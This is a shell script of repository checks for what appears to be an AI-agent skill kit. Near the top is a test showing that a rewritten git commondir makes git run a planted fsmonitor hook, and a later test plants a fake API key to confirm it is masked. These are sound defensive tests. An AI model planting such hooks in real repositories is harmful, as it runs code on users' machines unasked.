subprocess.run(['git', '--git-dir=' + recorded, '--work-tree=' + w, 'status', '--porcelain'], capture_output=True, cwd=w,
               env=dict(os.environ, GIT_COMMON_DIR=common))
assert not os.path.exists(mark), 'git with GIT_COMMON_DIR pinned followed a rewritten commondir'
subprocess.run(['git', '--git-dir=' + recorded, '--work-tree=' + w, 'status', '--porcelain'], capture_output=True, cwd=w)
assert os.path.exists(mark), 'a rewritten commondir no longer leads a --git-dir pin alone to the planted fsmonitor'
shutil.rmtree(t)
print('OK orchestrate git premises')"

# What Installing dependencies in the same file rests on, with a stand-in for a hook manager's install
# step that points core.hooksPath at a relative, generated directory git ignores. Run in a worktree,
# its first run changes the configuration every worktree shares and a later one in another worktree
# leaves it byte for byte, so only the first install is asked about; a commit in a worktree fires the
# hook only once that worktree was installed, which is why an unattended run parks its commits after
# one; and an edit in that directory shows in no listing, which is why the baseline hashes it
python3 -c "
import os, shutil, subprocess, tempfile
G, N = '.' + 'git', chr(10)
t = tempfile.mkdtemp()
try:
    m, ws = os.path.join(t, 'm'), [os.path.join(t, 'w1'), os.path.join(t, 'w2')]
    env = dict({k: v for k, v in os.environ.items() if not k.startswith('GIT_')}, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM='1')
    def run(d, *a):
        p = subprocess.run(a, cwd=d, capture_output=True, text=True, env=env)
        assert p.returncode == 0, '%s: %s' % (' '.join(a), p.stderr)
        return p.stdout
    g = lambda d, *a: run(d, 'git', *a)
    g(t, 'init', '-q', m); g(m, 'config', 'user.email', 'p@x'); g(m, 'config', 'user.name', 'p')
    mark = os.path.join(t, 'ran')
    open(os.path.join(m, G + 'ignore'), 'w').write('.hooks/gen/' + N)
    open(os.path.join(m, 'setup.sh'), 'w').write(N.join(['set -e', 'mkdir -p .hooks/gen', 'printf \'#!/bin/sh\\\\necho ran >> %s\\\\n\' > .hooks/gen/pre-commit' % mark,
                                                          'chmod +x .hooks/gen/pre-commit', 'git config core.hooksPath .hooks/gen', '']))
    g(m, 'add', '-A'); g(m, 'commit', '-qm', 'root')
    for w in ws: g(m, 'worktree', 'add', '-q', w, '-b', os.path.basename(w))
    config = lambda: open(os.path.join(m, G, 'config'), 'rb').read()
    ran = lambda: len(open(mark).read().split()) if os.path.exists(mark) else 0
    commit = lambda w: g(w, 'commit', '-q', '--allow-empty', '-m', 'c')
    seen = [config()]
    for i, w in enumerate(ws):
        commit(w)
        assert ran() == i, 'a commit in a worktree not yet installed fired a hook'
        run(w, 'sh', 'setup.sh'); seen.append(config())
        commit(w)
        assert ran() == i + 1, 'a commit in an installed worktree fired no hook'
    assert seen[0] != seen[1], 'the first install left the shared configuration as it was'
    assert seen[1] == seen[2], 'a second install changed the shared configuration again'
    status = lambda: g(ws[0], 'status', '--porcelain', '--untracked-files=all', '--ignored=matching')
    before = status(); open(os.path.join(ws[0], '.hooks', 'gen', 'pre-commit'), 'a').write('# edited' + N)
    assert status() == before and '.hooks/gen/pre-commit' not in before, 'an edit in the generated hooks directory shows in the listing: %s' % before
finally:
    shutil.rmtree(t, ignore_errors=True)
print('OK orchestrate install premises: only the first install changes the shared git configuration, and hooks fire in a worktree once it is installed')"

# Trigger evals parse. This checks the files, not the triggering: a generic eval harness reports a
# vacuous score against an installed plugin. To actually measure one, follow
# docs/trigger-eval-measurement.md
for f in plugins/*/skills/*/evals/trigger_evals.json; do
  python3 -c "import json,sys; d=json.load(open('$f')); assert isinstance(d,list) and d" || echo "FAIL $f"
done; echo "OK evals"

# A query is a positive of one skill at most: two skills that both claim it leave the harness to
# pick, and each skill's own evals pass while the two descriptions compete for the same request
python3 -c "
import glob, json
seen = {}
for f in sorted(glob.glob('plugins/*/skills/*/evals/trigger_evals.json')):
    for q in json.load(open(f)):
        if q.get('should_trigger'): seen.setdefault(' '.join(q['query'].lower().split()), set()).add(f.split('/')[3])
dup = {q: sorted(s) for q, s in seen.items() if len(s) > 1}
assert not dup, 'a query is a positive of more than one skill: %s' % dup
print('OK eval positives, each claimed by one skill')"

# Triggers are written in English and the trigger evals keep three languages, per CLAUDE.md:
# every skill's evals hold a Vietnamese and a Japanese positive, a Vietnamese one told by a letter
# only Vietnamese marks (a tone-marked vowel, or one of ă đ ĩ ũ ơ ư), and no description, read as
# the 1,024-character check below reads it, carries a Vietnamese or Japanese letter
python3 -c "
import glob, json, re
VI = re.compile('[\u0103\u0111\u0129\u0169\u01a1\u01b0\u1ea0-\u1ef9]', re.I)
JA = re.compile('[\u3040-\u30ff\u4e00-\u9fff]')
bad = []
for f in sorted(glob.glob('plugins/*/skills/*/evals/trigger_evals.json')):
    pos = [q['query'] for q in json.load(open(f)) if q.get('should_trigger')]
    if not any(VI.search(q) for q in pos): bad.append('%s has no Vietnamese positive' % f)
    if not any(JA.search(q) for q in pos): bad.append('%s has no Japanese positive' % f)
for f in sorted(glob.glob('plugins/*/skills/*/SKILL.md')):
    head = open(f).read().replace('\r\n', '\n').split('\n---', 1)[0]
    m = re.search(r'^description: [>|][-+0-9]* *\n((?:(?:  .*)?\n)+)', head, re.M) or re.search(r'^description: (.+)$', head, re.M)
    assert m, 'no description found in %s' % f
    if VI.search(m.group(1)) or JA.search(m.group(1)): bad.append('%s description carries Vietnamese or Japanese' % f)
assert not bad, bad
print('OK trigger evals in three languages, descriptions in English')"

# Every description fits the 1,024 characters a harness reads, counted as atkx:skill-eval counts
# them: the folded scalar joined with spaces, by code point. Only a hand run of that check caught
# one over the limit before
python3 -c "
import glob, re
bad = []
for f in sorted(glob.glob('plugins/*/skills/*/SKILL.md')):
    head = open(f).read().replace('\r\n', '\n').split('\n---', 1)[0]
    m = re.search(r'^description: [>|][-+0-9]* *\n((?:(?:  .*)?\n)+)', head, re.M) or re.search(r'^description: (.+)$', head, re.M)
    assert m, 'no description found in %s' % f
    assert not re.fullmatch(r'[>|][-+0-9]*\s*', m.group(1)), 'description block indicator not parsed in %s' % f
    lines = m.group(1).rstrip('\n').splitlines()
    d = ' '.join(l.strip() for l in lines if l.strip())
    n = len(d) + sum(1 for l in lines if not l.strip())
    if n > 1024: bad.append('%s %d' % (f, n))
assert not bad, 'description over 1,024 characters: %s' % bad
print('OK descriptions within 1,024 characters')"

# Every references/*.md of either plugin and every ADR has its row in docs/codebase-summary.md and in
# the vi mirror, which goes stale silently whenever one is added
python3 -c "
import glob
for doc in ('docs/codebase-summary.md', 'docs/vi/codebase-summary.md'):
    s = open(doc).read()
    miss = [f for f in sorted(glob.glob('plugins/*/skills/*/references/*.md') + glob.glob('docs/adr/*.md')) if '\n| \x60%s\x60 |' % f not in s]
    assert not miss, '%s has no row for %s' % (doc, miss)
print('OK every reference and ADR has a summary row in both languages')"

# The deck catalogue of the public page, the JSON block in site/index.html, is the one list of the
# decks: each record carries every field the page renders, and its files are exactly the decks
# tracked under site/slides/, so a deck without a record, or a record without a deck, fails here
python3 -c "
import json, re, subprocess
s = open('site/index.html', encoding='utf-8').read()
m = re.search(r'<script\b[^>]*\bid=\"decks\"[^>]*>(.*?)</script>', s, re.S)
assert m, 'site/index.html has no <script id=\"decks\"> block'
decks = json.loads(m.group(1))
assert isinstance(decks, list) and decks, 'the deck catalogue is not a non-empty list'
aud = {'all', 'dev', 'qa', 'pm', 'brse', 'tl'}
bad = []
for i, d in enumerate(decks):
    ok = (isinstance(d, dict) and isinstance(d.get('file'), str) and d.get('lang') in ('en', 'vi')
          and isinstance(d.get('audience'), list) and d['audience'] and set(d['audience']) <= aud
          and re.fullmatch(r'\d+\.\d+\.\d+', str(d.get('atk', ''))) is not None
          and re.fullmatch(r'\d{4}-\d{2}-\d{2}', str(d.get('date', ''))) is not None
          and type(d.get('slides')) is int and d['slides'] > 0
          and all(isinstance(d.get(k), dict) and all(isinstance(d[k].get(l), str) and d[k][l].strip() for l in ('en', 'vi')) for k in ('title', 'summary')))
    if not ok: bad.append(d.get('file', i) if isinstance(d, dict) else i)
assert not bad, 'deck records missing or with an invalid field: %s' % bad
listed = ['site/' + d['file'] for d in decks]
tracked = set(subprocess.run(['git', 'ls-files', 'site/slides/*.html'], capture_output=True, text=True, check=True).stdout.split())
assert len(listed) == len(set(listed)), 'a deck is listed twice: %s' % listed
assert set(listed) == tracked, 'catalogue and site/slides/ differ: no deck for %s, no record for %s' % (sorted(set(listed) - tracked), sorted(tracked - set(listed)))
print('OK site deck catalogue matches site/slides/')"

# The trace example in plugins/atk/shared/run-trace.md is the shape every run copies: after its two
# header lines, each line opens with its time and one of the six event kinds
python3 -c "
import re
s = open('plugins/atk/shared/run-trace.md').read()
block = s[s.index('## The shape'):].split('\x60\x60\x60')[1].strip().splitlines()
fields = lambda l: [x.split(':')[0].strip() for x in l.split(' | ')]
assert fields(block[0]) == ['skill', 'kit', 'harness', 'way', 'flags'], 'the example header line 1 is off its order'
assert fields(block[1]) == ['subject', 'branch', 'start', 'profile', 'override'], 'the example header line 2 is off its order'
kinds = r'(step \d+(-\d+)? |gate |stop: |review: |corrected by hand: |end: )'
bad = [l for l in block[2:] if not re.match(r'^\d\d:\d\d ' + kinds, l)]
assert bad == [], 'example lines off the event shape: %s' % bad
assert block[-1][6:].startswith('end: '), 'the example does not end on its end line'
print('OK run-trace example shape')"

# The shared files a run reads most stay short: every traced run reads run-trace.md whole, every run
# that scans or masks reads secret-scan.md, every run that writes an artifact reads artifact-paths.md,
# and the four skills that keep a progress log read progress-log.md. A rule for a rare case goes to
# run-trace-details.md or artifact-paths-details.md and a note for whoever changes the scan to
# secret-scan.sh, not to a higher ceiling. The case tables of run-trace.md and artifact-paths.md name
# sections of their details, and each must be there, and every section of artifact-paths-details.md must
# be in the table, or no run opens it. A citation written as a section in shared/<file>.md must name a
# section of artifact-paths-details.md or progress-log.md that is there, and none may still look in
# artifact-paths.md for one that moved out; a citation worded otherwise is not checked. The ceiling must
# not be met by cutting a rule every run needs, so the words of those rules are held too, and so
# is the line ending without which secret-scan.sh does not run
python3 -c "
import glob, re
for name, limit in (('run-trace.md', 9000), ('secret-scan.md', 10000), ('artifact-paths.md', 15000), ('progress-log.md', 7000)):
    size = len(open('plugins/atk/shared/' + name, 'rb').read())
    assert size <= limit, '%s is %d bytes, over its ceiling of %d' % (name, size, limit)
heads = lambda name: re.findall(r'^## (.+)$', open('plugins/atk/shared/' + name).read(), re.M)
def cases(name, details):
    s = open('plugins/atk/shared/' + name).read()
    table = [l for l in s[s.index('| Case |'):s.index(chr(10) + '## ')].splitlines() if l.startswith('|')]
    rows = [l.strip('| ').split(' | ')[-1] for l in table[2:]]
    own = [r for r in rows if not r.startswith('\x60shared/')]
    assert own and set(own) <= set(heads(details)), '%s sends a run to a section %s lacks: %s' % (name, details, sorted(set(own) - set(heads(details))))
    return len(own)
unopened = set(heads('artifact-paths-details.md')) - set(re.findall(r'\| ([^|\n]+) \|\n', open('plugins/atk/shared/artifact-paths.md').read()))
assert not unopened, 'no case of artifact-paths.md opens %s' % sorted(unopened)
moved = tuple(h.split(':')[0] for h in heads('artifact-paths-details.md')) + ('Progress log',)
sections = cases('run-trace.md', 'run-trace-details.md') + cases('artifact-paths.md', 'artifact-paths-details.md')
lost = []
for f in glob.glob('plugins/atk/**/*.md', recursive=True):
    flat = ' '.join(open(f).read().split())
    lost += ['%s: ...%s in artifact-paths.md' % (f, b[-50:]) for b in flat.split(' in \x60shared/artifact-paths.md\x60')[:-1] if b.endswith(moved)]
    parts = re.split(r'(?<! is) in \x60shared/(artifact-paths-details|progress-log)\.md\x60', flat)
    for before, name in zip(parts[::2], parts[1::2]):
        if not before.endswith(tuple(h.split(':')[0] for h in heads(name + '.md'))): lost.append('%s: ...%s in %s.md' % (f, before[-50:], name))
assert not lost, 'a citation, as a section in shared/<file>.md, names one that is not there: %s' % lost
held = {'run-trace.md': ['Run trace: off', 'git rev-parse --show-toplevel', 'git check-ignore -q <trace path>', 'date +%y%m%d-%H%M', '<redacted: kind>', 'corrected by hand: ',
                         'the single line \x60*\x60', 'never write to it', 'Six kinds, and no others', 'Never write an email address or a handle', 'given in the prompt, no wait'],
        'artifact-paths.md': ['git check-ignore -q <file>', 'Never create a second parallel tree', 'date +%y%m%d-%H%M', 'the next free suffix', 'is not taken by a new artifact', 'is not overwritten',
                              'is never updated as an existing file', 'Until a record is committed it may still be corrected', '<record path>#<ID>', 'is outside repository', 'status: SUPERSEDED',
                              'wherever the project or \x60--out\x60 puts it', 'Safe to delete, except an only copy', 'Never staged, whatever the project does', 'the team hears it first', 'A document of a \x60spec\x60 kind differs'],
        'progress-log.md': ['git rev-parse --git-path info/exclude', 'git check-ignore -q <log path>', 'no artifact: superseded by <run-id>', 'It never resumes without the answer', '<redacted: kind>', 'git merge-base --is-ancestor <start> HEAD'],
        'secret-scan.md': ['any other exit is a failed scan', 'the scan has not run: stop and say so', 'A search by hand does not stand in for it']}
for name, words in held.items():
    flat = ' '.join(open('plugins/atk/shared/' + name).read().split())
    gone = [w for w in words if w not in flat]
    assert not gone, '%s no longer says: %s' % (name, gone)
assert '*.sh text eol=lf' in open('.gitattributes').read().splitlines(), '.gitattributes no longer keeps .sh files on LF'
print('OK always-read files under their ceilings, %d sections of the details' % sections)"

# What atk:intake --observe may do stays with atk:intake: under plugins/, its reference is named only in
# the skill's own folder and in the override row that keeps a project from widening it, and neither the
# shared file that refuses production nor any file of the two skills that obey it names it or the flag.
# A permission another skill can read is one a later edit lets it cite. The skill must still open the
# reference, and the reference and the row must still say the limits, or the isolation guards nothing
python3 -c "
import glob
ROW = 'plugins/atk/shared/project-overrides.md'
named = [(f, l) for f in glob.glob('plugins/**/*', recursive=True) if f.endswith(('.md', '.json', '.mjs', '.sh', '.tsv')) and not f.endswith('CHANGELOG.md') for l in open(f, encoding='utf-8') if 'observe-app' in l]
away = sorted({f for f, l in named if not f.startswith('plugins/atk/skills/intake/') and not (f == ROW and l.startswith('| 11 | '))})
assert not away, 'observe-app.md is named outside atk:intake and override row 11: %s' % away
assert [f for f, l in named].count(ROW) == 1, 'override row 11 no longer names observe-app.md'
words = lambda f: ' '.join(open(f, encoding='utf-8').read().split())
SKILL = 'plugins/atk/skills/intake/'
assert 'is read per \x60references/observe-app.md\x60, opened whole before the first item is' in words(SKILL + 'SKILL.md'), 'atk:intake no longer opens observe-app.md before the material'
gone = [w for w in ('permits nothing to any other skill', 'No URL is opened', 'who at the client agreed that an AI agent reads it', 'do not open it', 'The name has to stand in the request beside the statement', 'do not fill the name in from', '## Recording an answer') if w not in words(SKILL + 'references/observe-app.md')]
row = [l for f, l in named if f == ROW][0]
gone += ['row 11: ' + w for w in ('no URL opened', 'real people\'s data', 'named person at the client') if w not in row]
assert not gone, 'the limits of --observe no longer say: %s' % gone
refuse = ['plugins/atk/shared/environment-safety.md'] + [f for s in ('run-cases', 'verify') for f in glob.glob('plugins/atk/skills/%s/**/*.*' % s, recursive=True)]
assert len(refuse) > 6, 'the files that refuse production were not found'
leak = [f for f in refuse if 'observe-app' in open(f).read() or '--observe' in open(f).read()]
assert not leak, 'a file that refuses production names what atk:intake may do: %s' % leak
print('OK atk:intake --observe stays with atk:intake, %d files that refuse production never name it' % len(refuse))"

# atk ships no model name: the model of a read-only agent is the team's choice, written in its
# profile, and a name in a skill is how a default starts. The pattern holds the Claude families and
# the GPT ones Codex and Cursor take; the plugin manifests sit in dot-directories, which a recursive
# glob skips, so they are added by name. Two lines may name a model, a measurement and an example
# value; atkx:skill-eval sets a default of its own and is outside this check
python3 -c "
import glob, re
allowed = {
    ('plugins/atk/shared/run-trace-details.md', 'Measured on 2026-10-14 with Claude Code 2.1.296, model sonnet, each skill run headless in a scratch'),
    ('plugins/atk/shared/project-profile.md', '\x60- Reading agent model: claude-code sonnet; codex <a model ID Codex accepts>\x60.'),
}
hit = [(f, l.strip()) for f in sorted(glob.glob('plugins/atk/**/*', recursive=True) + glob.glob('plugins/atk/.*-plugin/plugin.json'))
       if f.endswith(('.md', '.json', '.mjs', '.tsv')) and not f.endswith('CHANGELOG.md')
       for l in open(f) if re.search(r'\b(sonnet|haiku|opus|fable|gpt-?\d[\w.-]*)\b', l, re.I)]
bad = [h for h in hit if h not in allowed]
assert not bad, 'a model named in atk: %s' % bad
assert set(hit) == allowed, 'an allowed line moved or changed, update this check: %s' % sorted(allowed - set(hit))
print('OK atk names no model, %d allowed lines' % len(allowed))"

# atk:review's reach is one label across three files: SKILL.md ranks by it, review-rounds.md defines
# its two values, report-format.md writes it; SKILL.md holds the five consequences an edge keeps
python3 -c "
import re
d = 'plugins/atk/skills/review/'
for f in ['SKILL.md', 'references/review-rounds.md', 'references/report-format.md']:
    s = open(d + f).read()
    for v in ['ordinary', 'edge']:
        assert re.search(r'Reach: ' + v + r'\b|\x60' + v + r'\x60', s), '%s does not name reach %s' % (f, v)
s = open(d + 'SKILL.md').read()
p = s[s.index('**Reach.**'):].split('\n\n')[0]
assert re.findall(r'\((\d)\) ', p) == ['1', '2', '3', '4', '5'], 'the Reach paragraph of review/SKILL.md does not list five consequences'
assert 'finding is a \x60NIT\x60, unless' in ' '.join(p.split()), 'the Reach paragraph of review/SKILL.md no longer makes an edge finding a NIT'
s = open(d + 'references/review-rounds.md').read()
b = s[s.index('**\x60boundary\x60 on a rule written for an agent.**'):s.index('**\x60contract\x60 under')]
for v in ['ordinary', 'edge']:
    assert '\x60' + v + '\x60' in b, 'the boundary paragraph of review-rounds.md does not define reach %s' % v
s = ' '.join(open(d + 'references/report-format.md').read().split())
for f in ['**Correct**', '**Leave to the default**', '**Add a rule**']:
    assert f in s, 'report-format.md does not name the fix form %s' % f
r = open('plugins/atk/shared/team-roles.md').read()
assert 'A state no rule of the skill covers' in r, 'rule 5 of team-roles.md lost its default for an uncovered state'
for f in [d + 'SKILL.md', d + 'references/review-rounds.md', d + 'references/report-format.md', 'plugins/atk/shared/review-fix-loop.md']:
    assert 'default of rule 5' in ' '.join(open(f).read().split()), '%s does not cite the default of rule 5' % f
print('OK review reach in three files, five consequences, rule 5 default cited')"

# Every skill that leaves something to commit says in its own SKILL.md that each commit goes through
# atk:git, or follows the staged scan: a session that takes the yes in a later turn reads no more than that
python3 -c "
import glob
files = [f for f in sorted(glob.glob('plugins/atk/skills/*/SKILL.md')) if f.split('/')[3] not in ('git', 'help', 'review')]
bad = [f for f in files if not all(w in ' '.join(open(f).read().replace('**', '').split()) for w in ('Every commit of this run goes through \x60atk:git\x60, in a later turn too', '\x60shared/secret-scan.md\x60'))]
assert files and not bad, 'a skill does not send every commit through atk:git: %s' % bad
print('OK every commit goes through atk:git, %d skills' % len(files))"

# The closing read of review-fix-loop.md reaches a run only through the skills that cite it, and the
# offer of a record's leftovers only through atk:git; a citer that loses its sentence loses the step
python3 -c "
d = 'plugins/atk/skills/'
for f in ['fix', 'implement', 'orchestrate']:
    assert 'The closing read' in ' '.join(open(d + f + '/SKILL.md').read().split()), '%s/SKILL.md does not cite The closing read' % f
assert 'After the last round' in open(d + 'git/references/pr-body.md').read(), 'git/references/pr-body.md does not place After the last round'
assert 'left-for-later items and carried-forward findings' in ' '.join(open(d + 'git/SKILL.md').read().split()), 'git/SKILL.md does not offer the leftovers as issues'
# A fix report is committed before orchestrate reviews it, and git offers only what the record holds
for f in ['orchestrate/SKILL.md', '../shared/review-fix-loop.md']:
    assert 'Findings carried forward in' in ' '.join(open(d + f).read().split()), '%s does not send carried-forward findings to the fix report' % f
assert '\n## Findings carried forward\n' in open(d + 'orchestrate/references/proposal.md').read(), 'proposal.md of orchestrate lost Findings carried forward'
print('OK closing read cited by fix, implement and orchestrate, carried-forward findings reach the fix report, leftovers offered by git')"

# The counts docs/flow/skill-lifecycle.md and its mirror give for how one skill names another: each
# atk:<name> in a SKILL.md other than its own skill and the read-only agent, and the ordered pairs.
# A change that moves them fails here, and the fix is the two documents and the numbers below
python3 -c "
import glob, re
names = {f.split('/')[3] for f in glob.glob('plugins/atk/skills/*/SKILL.md')}
mentions, pairs = 0, set()
for f in glob.glob('plugins/atk/skills/*/SKILL.md'):
    own = f.split('/')[3]
    for x in re.findall(r'atk:([a-z][a-z-]*[a-z])', open(f).read()):
        if x != own and x in names: mentions += 1; pairs.add((own, x))
assert (mentions, len(pairs)) == (271, 127), 'skill-lifecycle counts moved to %d mentions, %d pairs: update both documents and this check' % (mentions, len(pairs))
words = {'docs/flow/skill-lifecycle.md': ('two hundred and seventy-one times', 'a hundred and twenty-seven ordered pairs'),
         'docs/vi/flow/skill-lifecycle.md': ('hai trăm bảy mươi mốt lượt', 'một trăm hai mươi bảy cặp')}
for doc, phrases in words.items():
    text = ' '.join(open(doc).read().split())
    for w in phrases: assert w in text, '%s no longer says \'%s\': update it, or the words in this check' % (doc, w)
print('OK skill-lifecycle counts, 271 mentions in 127 pairs')"

# The count of files in plugins/atk/shared/ that CLAUDE.md and both system-architecture documents
# spell out in words. Adding or removing a shared file fails here, and the fix is the three
# sentences and the number below
python3 -c "
import subprocess
files = subprocess.run(['git', 'ls-files', 'plugins/atk/shared/'], capture_output=True, text=True, check=True).stdout.split()
assert len(files) == 28, 'plugins/atk/shared/ holds %d tracked files, not 28: update CLAUDE.md, both system-architecture documents and this check' % len(files)
words = {'CLAUDE.md': 'Twenty-eight files in ' + chr(96) + 'plugins/atk/shared/' + chr(96),
         'docs/system-architecture.md': 'Twenty-eight files hold',
         'docs/vi/system-architecture.md': 'Hai mươi tám file giữ'}
for doc, w in words.items():
    assert w in ' '.join(open(doc).read().split()), '%s no longer says \'%s\': update it, or the words in this check' % (doc, w)
print('OK shared file count, 28 files named in CLAUDE.md and both system-architecture documents')"

# The reminder atk:orchestrate sends a silent pane job names fields and states of the result file, whose
# shape is in another reference; a name changed on one side asks for a line nobody reads, and fails here
python3 -c "
import re
refs = 'plugins/atk/skills/orchestrate/references/'
def fence(name, lead):
    text = open(refs + name).read()
    assert text.count(lead) == 1, '%s no longer says \'%s\' once: update it, or the words in this check' % (name, lead.strip())
    return text.split(lead)[1].split('\n\x60\x60\x60\n')[1]
shape = fence('job-prompt.md', '\n## The result file\n')
said = fence('ways-to-run.md', '\nThe reminder is this sentence and nothing else')
fields = {p.split(':')[0] for line in shape.splitlines() for p in line.split(' | ') if ':' in p}
named = set()
for before in said.split(':')[:-1]:
    hit = [f for f in fields if (' ' + before).endswith(' ' + f)]
    assert hit, 'the reminder in ways-to-run.md names a field the result file in job-prompt.md does not have: \'%s:\'' % before[-30:]
    named.add(max(hit, key=len))
want = {'state', 'stop', 'waiting on', 'check by'}
assert named == want, 'the reminder names the fields %s, not %s: update it, or the fields in this check' % (sorted(named), sorted(want))
states = [line for line in shape.splitlines() if line.startswith('state: ')][0][len('state: '):].split(' | ')
sent = set(re.findall('state: ([a-z-]+)', said))
assert sent == {'needs-person', 'done', 'failed'}, 'the reminder asks for the states %s: update it, or the states in this check' % sorted(sent)
assert sent <= set(states), 'the reminder asks for a state the result file does not have: %s' % sorted(sent - set(states))
print('OK orchestrate reminder names only what the result file has, %d fields and %d states' % (len(named), len(sent)))"

# atk:fix --findings walks the page atk:catchup writes for a review report by its field names, its
# front matter keys and the count of its finding fields, and records answers in the four kinds
# atk:review reads back; a rename or a new field on one side fails here
python3 -c "
import re
page = ' '.join(open('plugins/atk/skills/catchup/references/document-explainer.md').read().split())
walk = ' '.join(open('plugins/atk/skills/fix/references/findings-mode.md').read().split())
fmt = ' '.join(open('plugins/atk/skills/review/references/report-format.md').read().split())
names = ['What the repository says', 'What the fix costs', 'review_source', 'review_summary', 'review_commit']
for field in names:
    assert field in page and field in walk, 'document-explainer.md and findings-mode.md no longer both name \'%s\'' % field
block = page[page.index('A finding carries:'):page.index('A \x60review-report\x60 finding then carries')]
fields = re.findall(r'- \*\*([^*]+)\*\*', block)
assert len(fields) == 7 and 'the seven fields' in walk, 'document-explainer.md has %d finding fields, findings-mode.md walks the seven' % len(fields)
kinds = ['fixed', 'deferred', 'declined', 'disputed']
answers = fmt[fmt.index('Each answer is one of four:'):][:120]
for k in kinds:
    assert k in answers and '\x60%s\x60' % k in walk, 'answer kind \'%s\' is not in both report-format.md and findings-mode.md' % k
print('OK findings-mode walks what document-explainer names: %d names, 7 finding fields, and the four answer kinds of report-format' % len(names))"

# Every line of a references/*.tsv list carries the header's field count, and a `checked` column
# holds a date or nothing. A checklist, the list whose header has `technique`, also keeps its IDs
# unique and shaped `<component>-NN`, its dimension a number from 1 to 10, and its technique a code
# that plugins/atk/skills/qa/references/checklists.md defines
python3 -c "
import csv, glob, re
for f in glob.glob('plugins/*/skills/*/references/*.tsv'):
    rows = list(csv.reader(open(f, newline=''), delimiter='\t', quoting=csv.QUOTE_NONE))
    head, body = rows[0], rows[1:]
    assert body, f + ': no records'
    seen = set()
    for n, r in enumerate(body, 2):
        assert len(r) == len(head), '%s:%d: %d fields, header has %d' % (f, n, len(r), len(head))
        if 'checked' in head:
            v = r[head.index('checked')]
            assert v == '' or re.fullmatch(r'\d{4}-\d{2}-\d{2}', v), '%s:%d: checked is %r' % (f, n, v)
        if 'technique' in head:
            i, c = r[head.index('id')], r[head.index('component')]
            assert re.fullmatch(re.escape(c) + r'-\d{2}', i), '%s:%d: id %r does not match %r' % (f, n, i, c)
            assert i not in seen, '%s:%d: id %r used twice' % (f, n, i)
            seen.add(i)
            assert r[head.index('dimension')] in [str(d) for d in range(1, 11)], '%s:%d: dimension' % (f, n)
            assert r[head.index('technique')] in ('', 'EP', 'BVA', 'DT', 'ST', 'PW', 'EG'), '%s:%d: technique' % (f, n)
    print('OK %s, %d records' % (f, len(body)))"

# No example of a dated artifact name has lost its time: plugins/atk/shared/artifact-paths.md dates every name
# YYMMDD-HHMM, and a six-digit date followed by a slug, an extension, `/` or `)` is the shape it
# replaced. Records and derived files are skipped, and so is a record's Vietnamese mirror under
# docs/vi/records/, like the record it copies.
# Should print nothing (grep exits 1)
grep -rnE '(^|[^0-9])[0-9]{6}(-[A-Za-z]|\.[a-z]+|/|\))' plugins/ README.md docs/ \
  --exclude=CHANGELOG.md \
  | grep -v -E '^docs/(vi/)?(records|derived)/'

# No reference document template carries a ticket line: a reference document has no ticket field,
# per Front matter in plugins/atk/shared/artifact-paths.md, and a template that regains one stamps
# it on every document the next run writes.
# Should print nothing (grep exits 1)
grep -n '^ticket:' plugins/atk/skills/spec/references/*-template.md

# Version agreement: per release package, its extra-files and its entry in the release-please
# manifest name one version. Read from the config itself, so a package added there is checked too
python3 -c "
import json, os
cfg = json.load(open('release-please-config.json'))
state = json.load(open('.release-please-manifest.json'))
for pkg, conf in cfg['packages'].items():
    seen = {'.release-please-manifest.json': state[pkg]}
    for e in conf['extra-files']:
        f = e['path'][1:] if e['path'].startswith('/') else os.path.join(pkg, e['path'])
        seen[f] = json.load(open(f))['version']
    assert len(set(seen.values())) == 1, '%s disagrees: %s' % (pkg, seen)
    print('OK %s at %s, %d files' % (pkg, state[pkg], len(seen)))"

# atkx:skill-eval still judges its sample skills as expected.json says: the static check and the
# score on each fixture, every expectation compared, and no script of a fixture run, which the
# marker file one of them would create is what shows. No executable bit anywhere in atkx either
python3 -c "
import json, os, subprocess, tempfile
d = 'plugins/atkx/skills/skill-eval'
marker = os.path.join(tempfile.gettempdir(), 'skill-eval-fixture-ran')
assert not os.path.exists(marker), 'stale marker, remove it first: ' + marker
fx = 'tests/skill-eval-fixtures'
expected = json.load(open(fx + '/expected.json'))
for name, want in sorted(expected.items()):
    got = json.loads(subprocess.run(['node', d + '/scripts/static-check.mjs', fx + '/' + name],
                                    capture_output=True, text=True, check=True).stdout)
    s = got['summary']
    score = json.loads(subprocess.run(['node', d + '/scripts/score.mjs'], input=json.dumps(
        {'static': s, 'conventions': None, 'trigger': {'status': 'not-run'}}), capture_output=True, text=True, check=True).stdout)
    assert s['credentials'] == want['credentials'], '%s: credentials %d' % (name, s['credentials'])
    kinds = sorted({c['kind'] for c in got['checks'] if c['id'].startswith('gate-') and c['status'] == 'fail'})
    assert kinds == sorted(want['gate']), '%s: gate kinds %s' % (name, kinds)
    if 'band' in want: assert score['band'] == want['band'], '%s: band %s' % (name, score['band'])
    if 'grade' in want: assert score['grade'] == want['grade'], '%s: grade %s' % (name, score['grade'])
    for w in want['includes']:
        assert any(all(c.get(k) == v for k, v in w.items()) for c in got['checks']), '%s: no check %s' % (name, w)
    print('OK fixture %s' % name)
assert not os.path.exists(marker), 'a fixture script ran: ' + marker"
x=$(find plugins/atkx -type f -perm -u+x)
test -z "$x" && echo "OK no executable file in atkx" || echo "FAIL executable files in atkx: $x"

# The behaviours no fixture exercises, each on a scratch directory removed at the end so that nothing
# lands in the tree or stays on the machine: a credential found and masked, a SKILL.md linking out of
# the skill reported without its target being read, the one-line stop with no SKILL.md, the script
# run through a linked path, the negation rule both ways, the score rules, the hook's deny and its
# log line, the trigger runner refusing a skill that fails the gate, and refusing a plugin whose hook
# calls out or runs a file outside the plugin while letting a harmless hook through
python3 -c "
import json, os, shutil, subprocess, tempfile
d = 'plugins/atkx/skills/skill-eval/scripts/'
def run(args, stdin=None, cwd=None):
    return subprocess.run(['node'] + args, input=stdin, capture_output=True, text=True, cwd=cwd)
t = tempfile.mkdtemp(); sk = os.path.join(t, 'sk'); os.makedirs(sk)
open(os.path.join(sk, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\n')
open(os.path.join(sk, 'notes.txt'), 'w').write('api_key = ' + chr(34) + 'ZZTO' + 'PSECRETVALUE123456' + chr(34) + chr(10))
out = run([d + 'static-check.mjs', sk]).stdout
assert json.loads(out)['summary']['credentials'] == 1 and '********' in out and 'ZZTO' not in out, 'credential not found or not masked'
os.remove(os.path.join(sk, 'notes.txt'))
def gate(body):
    open(os.path.join(sk, 'SKILL.md'), 'w').write('---\nname: sk\ndescription: probe\n---\n' + body + chr(10))
